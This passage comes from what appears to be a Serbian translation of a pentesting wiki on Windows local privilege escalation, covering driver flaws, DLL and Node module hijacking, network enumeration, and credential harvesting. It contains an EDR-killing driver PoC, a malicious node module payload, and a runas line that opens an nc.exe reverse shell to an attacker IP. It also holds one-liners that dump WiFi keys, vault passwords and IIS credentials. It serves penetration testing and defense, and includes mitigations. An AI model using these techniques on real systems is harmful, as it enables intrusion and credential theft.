- **Zloupotreba ovlašćenja / oracle**: apsolutna putanja `\Registry\...` pod kontrolom korisnika omogućava upravljačkom programu da upituje ključeve koje je izabrao napadač, otkriva njihovo postojanje putem povratnih kodova/evidencije, a ponekad i čita vrednosti kojima pozivalac ne bi mogao direktno da pristupi.
- **Oštećenje memorije kernela**: odredište za skalar, kao što je `&readValue`, usled zabune tipa tumači se kao `REG_QWORD`, `UNICODE_STRING` ili bafer određene veličine, u zavisnosti od tipa vrednosti registra.

Praktične napomene za eksploataciju:

- **Ublažavanje u Windowsu 8 i novijim verzijama**: ako upit zahvati **nepouzdanu košnicu** pomoću `RTL_QUERY_REGISTRY_DIRECT`, ali bez `RTL_QUERY_REGISTRY_TYPECHECK`, pozivi iz kernela dovode do pada sistema sa greškom `KERNEL_SECURITY_CHECK_FAILURE (0x139)`. Da bi ranjivost ostala iskoristiva, potražite **ključeve u pouzdanim sistemskim košnicama u koje napadač može da upisuje** , umesto da smeštate vrednosti pod `HKCU`.
- **Smeštanje vrednosti u pouzdanu košnicu**: pomoću alata NtObjectManager nabrojte upisive podključeve ispod `\Registry\Machine`, a zatim ponovo pokrenite pretragu sa dupliranim tokenom **niskog integriteta** da biste pronašli ključeve dostupne iz konteksta izolovanog okruženja:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: direktan upis od 8 bajtova u `int` od 4 bajta oštećuje susedne podatke na steku i može delimično da prepiše obližnji pokazivač na povratni poziv/funkciju.
- **`REG_SZ` / `REG_EXPAND_SZ`**: direktni režim očekuje da `EntryContext` pokazuje na `UNICODE_STRING`. Ako kod najpre učita `REG_DWORD` pod kontrolom napadača u skalar na steku, a zatim ponovo upotrebi isti bafer za čitanje niza, napadač kontroliše `Length`/`MaximumLength` i delimično utiče na pokazivač `Buffer`, što omogućava delimično kontrolisano pisanje u kernelu.
- **`REG_BINARY`**: за велике бинарне податке, директни режим третира први `LONG` у `EntryContext` као потписану величину бафера. Ако претходно читање `REG_DWORD` остави **негативну** вредност под контролом нападача у поново употребљеном скалару, следећи упит `REG_BINARY` директно копира бајтове нападача преко суседних ставки на стеку, што је често најједноставнији начин за потпуно преписивање показивача повратног позива.

Снажан образац за тражење: **хетерогена читања из регистра у исту променљиву на стеку без њене поновне иницијализације**. Претражите `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, показиваче `EntryContext` који се поново користе и путање кода у којима прво читање из регистра одређује да ли ће доћи до другог читања.

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>Злоупотреба недостајућег FILE_DEVICE_SECURE_OPEN на објектима уређаја (LPE + гашење EDR-а)

Неки потписани управљачки програми независних произвођача креирају објекат уређаја са снажним SDDL-ом помоћу IoCreateDeviceSecure, али заборављају да поставе FILE_DEVICE_SECURE_OPEN у DeviceCharacteristics. Без ове заставице, безбедни DACL се не примењује када се уређају приступа путем путање која садржи додатну компоненту, па било који корисник без привилегија може да добије ручицу коришћењем путање простора имена као што је:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\aštagod
- \\ .\\amsdk\\anyfile (из случаја из стварног света)

Када корисник може да отвори уређај, привилеговани IOCTL-ови које управљачки програм излаже могу се злоупотребити за LPE и неовлашћене измене. Примери могућности забележених у пракси:
- Враћање ручица са пуним приступом произвољним процесима (крађа токена / SYSTEM љуска преко DuplicateTokenEx/CreateProcessAsUser).
- Неограничено читање/писање сировог диска (неовлашћене измене ван мреже, трикови за постојаност при покретању система).
- Прекидање произвољних процеса, укључујући Protected Process/Light (PP/PPL), што омогућава гашење AV/EDR-а из корисничког простора преко језгра.

Минимални образац PoC-а (кориснички режим):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Мере ублажавања за програмере
- Увек поставите FILE_DEVICE_SECURE_OPEN при креирању објеката уређаја чији приступ треба да ограничава DACL.
- Проверите контекст позиваоца за привилеговане операције. Додајте провере PP/PPL пре него што дозволите прекидање процеса или враћање ручица.
- Ограничите IOCTL-ове (маске приступа, METHOD_*, валидација улаза) и размотрите моделе са посредником уместо директних привилегија језгра.

Идеје за откривање за тимове одбране
- Надгледајте отварање сумњивих имена уређаја из корисничког режима (нпр. \\ .\\amsdk*) и специфичне секвенце IOCTL-а које указују на злоупотребу.
- Примените Microsoft-ову листу блокираних рањивих управљачких програма (HVCI/WDAC/Smart App Control) и одржавајте сопствене листе дозвољених/забрањених ставки.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>Отмица DLL-ова преко PATH-а

Ако имате **дозволу за писање у фасциклу која се налази на PATH-у** , могли бисте да отмете DLL који процес учитава и **повећате привилегије**.<sup>[[2]](#references)</sup>

Проверите дозволе за све фасцикле унутар PATH-а:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

За више информација о злоупотреби ове провере:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>Отмица разрешавања Node.js / Electron модула преко `C:\node_modules`

Ово је варијанта **неконтролисане путање претраге у Windows-у** која погађа апликације **Node.js** и **Electron** када користе голи импорт, као што је `require("foo")`, а очекивани модул **недостаје**.<sup>[[20]](#references)</sup>

Node тражи пакете тако што се креће навише кроз стабло директоријума и проверава фасцикле `node_modules` у сваком родитељском директоријуму. У Windows-у, претрага може да стигне до корена диска, па апликација покренута из `C:\Users\Administrator\project\app.js` може да проверава:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

Ако **корисник са ниским привилегијама** може да направи `C:\node_modules`, може да постави злонамерни `foo.js` (или фасциклу пакета) и сачека да **Node/Electron процес са вишим привилегијама** покуша да разреши недостајућу зависност. Корисни терет се извршава у безбедносном контексту процеса жртве, па ово постаје **LPE** кад год се циљ извршава као администратор, из повишено привилегованог заказаног задатка/обухватне услуге или из аутоматски покренуте привилеговане десктоп апликације.

Ово је нарочито често када:

- је зависност наведена у `optionalDependencies`<sup>[[22]](#references)</sup>
- библиотека треће стране обавија `require("foo")` у `try/catch` и наставља са радом ако дође до грешке
- је пакет уклоњен из продукционих верзија, изостављен током паковања или није успео да се инсталира
- се рањиви `require()` налази дубоко у стаблу зависности, а не у коду главне апликације

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>Тражење рањивих циљева

Користите **Procmon** да бисте потврдили путању разрешавања:<sup>[[23]](#references)</sup>

- Филтрирајте по `Process Name` = извршна датотека циља (`node.exe`, EXE датотека Electron апликације или обухватни процес)
- Филтрирајте по `Path` `contains` `node_modules`
- Обратите пажњу на `NAME NOT FOUND` и последње успешно отварање унутар `C:\node_modules`

Корисни обрасци за преглед кода у распакованим датотекама `.asar` или изворном коду апликације:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>Eksploatacija

1. Утврдите **назив пакета који недостаје** на основу Procmon-а или прегледа изворног кода.
2. Направите директоријум за претрагу у корену ако већ не постоји:

```powershell
mkdir C:\node_modules
```

3. Поставите модул са тачно очекиваним називом:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Покрените апликацију жртве. Ако апликација покуша `require("foo")`, а легитимни модул не постоји, Node може да учита `C:\node_modules\foo.js`.

Примери недостајућих опционих модула из праксе који одговарају овом обрасцу укључују `bluebird` и `utf-8-validate`, али **техника** је оно што се може поново применити: пронађите било који **недостајући голи импорт** који ће привилеговани Windows Node/Electron процес разрешити.

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>Идеје за откривање и јачање заштите

- Упозорите када корисник направи `C:\node_modules` или упише нове датотеке/пакете `.js` у њега.
- Potražite procese visokog integriteta koji čitaju iz `C:\node_modules\*`.
- U produkciju uključite sve zavisnosti tokom izvršavanja i proverite upotrebu `optionalDependencies`.
- Pregledajte kôd trećih strana i potražite obrasce tihog ignorisanja grešaka `try { require("...") } catch {}`.
- Onemogućite opcionalne provere ako biblioteka to podržava (na primer, neke `ws` instalacije mogu da izbegnu zastarelu proveru za `utf-8-validate` pomoću `WS_NO_UTF_8_VALIDATE=1`).

## <span class="translation-source-anchor" id="network"></span>Мрежа

### <span class="translation-source-anchor" id="shares"></span>Deljeni resursi

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>Datoteka hosts

Proverite da li su u datoteci hosts hardkodirani podaci o drugim poznatim računarima

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>Mrežni interfejsi i DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>Otvoreni portovi

Proverite **ograničene usluge** sa spoljne strane

```bash
netstat -ano #Opened ports?
```

Za lokalni proces koji osluškuje port, povežite njegov PID sa vlasnikom procesa, putanjom izvršne datoteke i uslugom ili planiranim zadatkom koji ga pokreće. Usluga za daljinsko upravljanje može omogućiti pristup kao korisnik radne površine samo ako joj to dozvoljavaju autentifikacija i kontrole komandi. Prilagođena TCP aplikacija koja radi pod nalogom sa višim privilegijama zaseban je cilj za proveru: proces koji osluškuje port i putanja binarne datoteke pasivni su tragovi, dok putanja do oštećenja memorije koja zahteva autentifikaciju nalaže analizu te konkretne binarne datoteke i ulaznih podataka koji joj mogu biti prosleđeni. Ako deluje da otvoreni port pripada sistemskom procesu, uporedite ga sa [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface) pre nego što utvrdite koja je pozadinska usluga u pitanju; samo pravilo za prosleđivanje ne dokazuje da je odredište dostupno ili ranjivo.

### <span class="translation-source-anchor" id="routing-table"></span>Tabela rutiranja

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>ARP tabela

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>Pravila zaštitnog zida

[**Na ovoj stranici potražite komande povezane sa zaštitnim zidom**](../basic-cmd-for-pentesters.md#firewall) **(izlistavanje pravila, kreiranje pravila, isključivanje i još mnogo toga...)**

Još[ komandi za popisivanje mreže potražite ovde](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Windows podsistem za Linux (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

Binarna datoteka `bash.exe` može se naći i u `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`

Ako dobijete pristup kao root korisnik, možete osluškivati na bilo kom portu (prvi put kada upotrebite `nc.exe` za osluškivanje na portu, grafički interfejs će vas pitati da li `nc` treba da bude dozvoljen kroz zaštitni zid).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Da biste lako pokrenuli bash kao root, možete probati `--default-user root`

Možete istražiti `WSL` sistem datoteka u fascikli `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\`

Linux `root` nalog unutar WSL-a sam po sebi ne daje administratorska prava u Windowsu. Ako trenutni Windows identitet može da čita sistem datoteka neke distribucije, proverite datoteke istorije školjke (uključujući `/root/.bash_history`) u potrazi za komandama koje su možda zabeležile akreditive; za eskalaciju su i dalje potrebni važeći nalog sa višim privilegijama i dozvoljen način autentifikacije. Raspored `LocalState\rootfs` važi za starije WSL instalacije; WSL 2 obično čuva distribuciju na virtuelnom disku [`ext4.vhdx`](https://learn.microsoft.com/en-us/windows/wsl/disk-space), zato prvo utvrdite stvarnu distribuciju i putanju skladištenja. Izbegavajte ispisivanje sadržaja istorije tokom automatizovanog popisivanja.

## <span class="translation-source-anchor" id="windows-credentials"></span>Windows akreditivi

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Winlogon akreditivi

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

Tretirajte `DefaultUserName` i `DefaultDomainName` kao kontekst naloga, a ne kao akreditive. Neprazna vrednost `DefaultPassword` ili `AltDefaultPassword` predstavlja nalaz lozinke u otvorenom tekstu u registru. Ako je `AutoAdminLogon=1`, ali nijedna lozinka u otvorenom tekstu nije čitljiva, to je samo trag: [Sysinternals Autologon može da sačuva lozinku kao LSA tajnu](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), a uobičajeno čitanje registra ne utvrđuje da li ta tajna postoji niti da li se može preuzeti. Proverite prava pristupa i stvarnu konfiguraciju prijavljivanja pre nego što prijavite izložene akreditive.

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>Upravljač akreditivima / Windows trezor

Iz [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
Windows trezor čuva korisničke akreditive za servere, veb-sajtove i druge programe koje **Windows** može da koristi za **automatsko prijavljivanje korisnika**. Na prvi pogled može delovati da korisnici mogu da sačuvaju akreditive za sajtove kao što su Facebook, Twitter ili Gmail i da se pregledači automatski prijavljuju, ali to ne funkcioniše tako.

Windows trezor čuva akreditive pomoću kojih Windows može automatski da prijavi korisnike, što znači da svaka **Windows aplikacija kojoj su potrebni akreditivi za pristup resursu** (serveru ili veb-sajtu) **može da koristi ovaj Upravljač akreditivima** i Windows trezor, pa da koristi sačuvane akreditive umesto da korisnici svaki put unose korisničko ime i lozinku.

Osim ako aplikacije ne komuniciraju sa Upravljačem akreditivima, mislim da ne mogu da koriste akreditive za određeni resurs. Dakle, ako vaša aplikacija želi da koristi trezor, trebalo bi nekako da **komunicira sa Upravljačem akreditivima i zatraži akreditive za taj resurs** iz podrazumevanog skladišnog trezora.

Koristite `cmdkey` da biste izlistali sačuvane akreditive na računaru.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

Zatim možete da koristite `runas` sa opcijom `/savecred` da biste upotrebili sačuvane akreditive. Sledeći primer poziva udaljenu binarnu datoteku preko SMB deljenja.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

Korišćenje `runas` uz zadati skup akreditiva.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

Imajte na umu da mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html), ili iz [modula Empire Powershells](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1).

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP PasswordVault / Skladište akreditiva

Savremene Windows UWP aplikacije, Microsoft Edge i savremene sistemske usluge čuvaju tokene za autentifikaciju i lozinke u otvorenom tekstu u okviru `PasswordVault` platforme Universal Windows Platform (UWP) (dostupnog i kao `Web Credentials` u alatu `vaultcmd`). Ovaj prostor za skladištenje izolovan je po sesijama i može se dešifrovati nativno, bez administratorskih prava ili prava `SeDebugPrivilege`.

Izvršite ovu PowerShell komandu u aktivnoj sesiji korisnika da biste odmah izlistali i dešifrovali sva sačuvana korisnička imena i lozinke u otvorenom tekstu:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

**API za zaštitu podataka (DPAPI)** omogućava simetrično šifrovanje podataka i pretežno se koristi u operativnom sistemu Windows za simetrično šifrovanje asimetričnih privatnih ključeva. Ovo šifrovanje koristi tajnu korisnika ili sistema kako bi značajno doprinelo entropiji.

**DPAPI omogućava šifrovanje ključeva pomoću simetričnog ključa izvedenog iz korisnikovih tajni za prijavu**. U slučajevima šifrovanja sistema, koristi tajne za autentifikaciju domena sistema.

Šifrovani korisnički RSA ključevi, zaštićeni pomoću DPAPI-ja, čuvaju se u direktorijumu `%APPDATA%\Microsoft\Protect\{SID}`, gde `{SID}` predstavlja korisnikov [bezbednosni identifikator](https://en.wikipedia.org/wiki/Security_Identifier). **DPAPI ključ, smešten zajedno sa glavnim ključem koji štiti korisnikove privatne ključeve u istoj datoteci**, obično se sastoji od 64 bajta nasumičnih podataka. (Važno je napomenuti da je pristup ovom direktorijumu ograničen, pa se njegov sadržaj ne može izlistati pomoću komande `dir` u CMD-u, mada se može izlistati kroz PowerShell).

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

Za dešifrovanje možete koristiti **mimikatz modul** `dpapi::masterkey` uz odgovarajuće argumente (`/pvk` ili `/rpc`).

**Datoteke sa akreditivima zaštićene glavnom lozinkom** obično se nalaze u:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Za dešifrovanje možete koristiti **mimikatz modul** `dpapi::cred` uz odgovarajući `/masterkey`.\
Pomoću modula `sekurlsa::dpapi` možete **izvući mnoge DPAPI** **glavne ključeve** iz **memorije** (ako imate root pristup).


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>PowerShell akreditivi

**PowerShell akreditivi** često se koriste za **skriptovanje** i automatizacione zadatke, kao praktičan način za čuvanje šifrovanih akreditiva. Akreditivi su zaštićeni pomoću **DPAPI-ja**, što obično znači da ih može dešifrovati samo isti korisnik na istom računaru na kojem su kreirani.

Izvezena datoteka sa akreditivima može imati proizvoljno ime ili putanju sa ekstenzijom `.xml`. Kada skripta ili popis datoteka ukaže na takvu datoteku, utvrdite stvarnu putanju korisničkog profila za taj nalog, umesto da pretpostavite `C:\Users`: [Windows može da smesti profile na druga mesta](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). Čitljiva datoteka samo je trag; [Windowsov `Export-Clixml` vezuje šifrovani akreditiv za korisnika i računar koji su ga izvezli](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml), a svaki pronađeni nalog mora zasebno imati odgovarajuća prava na ciljnoj usluzi. Najpre proverite putanje i ACL-ove, ne prikazujući šifrovane niti nešifrovane vrednosti tokom rutinskog popisivanja.

Da biste **dešifrovali** PowerShell akreditive iz datoteke koja ih sadrži, možete uraditi sledeće:

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>Wi-Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>Sačuvane RDP veze

Možete ih pronaći na `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
i u `HKCU\Software\Microsoft\Terminal Server Client\Servers\`

### <span class="translation-source-anchor" id="recently-run-commands"></span>Nedavno pokrenute komande

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**Upravljač akreditivima za udaljenu radnu površinu**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

Koristite modul `dpapi::rdg` programa **Mimikatz** sa odgovarajućim `/masterkey` da biste **dešifrovali sve .rdg datoteke**\
Pomoću modula `sekurlsa::dpapi` programa Mimikatz možete **izvući mnoge glavne DPAPI ključeve** iz memorije

**mRemoteNG koristi drugačije skladište veza.** Pregledajte čitljive XML datoteke u `%APPDATA%\mRemoteNG` i korisničkoj fascikli Documents, uključujući datoteke sa uobičajenim nazivima kao što je `config.xml`. Identifikujte šemu veza i šifrovane atribute `Password` pre nego što XML datoteku smatrate tragom do akreditiva. Sačuvana vrednost nije DPAPI/RDCMan lozinka; oporavak zavisi od postavki šifrovanja datoteke i od toga da li je korišćena prilagođena glavna lozinka. Izbegavajte ispisivanje šifrovanih vrednosti tokom široke enumeracije.

**Izvezi profila Remote Desktop Plus** mogu biti čitljivi i u korisničkim direktorijumima ili deljenoj administrativnoj fascikli. Zastareli izvoz `profiles.xml` sadrži unose `Data/Profile` sa elementima `ProfileName`, `Password` i `Secure`. Neprazan element lozinke smatrajte tragom do akreditiva, ali ga nemojte ispisivati niti pretpostavljati da je u otvorenom tekstu: [proizvođač navodi](https://www.donkz.nl/) da zaštita profila može biti vezana za nalog i računar na kojima je profil kreiran ili podešena manje strogo. Potvrdite poreklo datoteke i uslove oporavka pre nego što se oslonite na nju.

### <span class="translation-source-anchor" id="sticky-notes"></span>Lepljive beleške

Ljudi često koriste aplikaciju Sticky Notes na Windows radnim stanicama da **sačuvaju lozinke** i druge informacije, ne shvatajući da je u pitanju datoteka baze podataka. Ova datoteka se nalazi na `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` i uvek vredi potražiti je i pregledati.

Ljudi ponekad čuvaju lozinke i druge informacije u aplikacijama za lepljive beleške. Microsoftova upakovana aplikacija Sticky Notes obično čuva beleške na lokaciji `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`; starije ili druge aplikacije mogu koristiti druga skladišta u korisničkom profilu, uključujući LevelDB. Identifikujte instaliranu aplikaciju i format skladištenja pre nego što odsustvo SQLite datoteke protumačite kao odsustvo beleški.

Ako Sticky Notes koristi SQLite zapisivanje unapred (WAL), sama kopija datoteke `plum.sqlite` može izostaviti nedavno potvrđene beleške. Sačuvajte odgovarajuću datoteku `plum.sqlite-wal` uz doslednu kopiju baze podataka i uključite `plum.sqlite-shm` ako je dostupna; indeks deljene memorije može ponovo da se izgradi, ali WAL je deo trajnog stanja baze podataka. Pogledajte [SQLite dokumentaciju o WAL-u](https://www.sqlite.org/wal.html). Beleška koja sadrži ime naloga ili lozinku samo je trag do akreditiva: zasebno proverite nalog, dozvoljeni pristup i ponovnu upotrebu lozinke. Za zapis u upravljaču lozinkama koji je šifrovan potrebni su i njegov stvarni ključ za dešifrovanje i tumačenje specifično za aplikaciju da bi mogao da potvrdi prijavu sa višim privilegijama.

### AppCmd.exe

**Imajte na umu da je za oporavak lozinki iz AppCmd.exe neophodno da budete administrator i da program pokrenete sa nivoom visokog integriteta.**\
**AppCmd.exe** se nalazi u direktorijumu `%systemroot%\system32\inetsrv\`.\
Ako ova datoteka postoji, moguće je da su konfigurisani neki **akreditivi** koji se mogu **oporaviti**.

Ovaj kôd je izdvojen iz [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1):

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

Proverite da li `C:\Windows\CCM\SCClient.exe` postoji.\
Instalacioni programi se **pokreću sa SYSTEM privilegijama**, a mnogi su podložni **DLL bočnom učitavanju (informacije sa** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)).

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>Datoteke i registar (akreditivi)

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>Artefakti akreditiva u registru alata za podršku

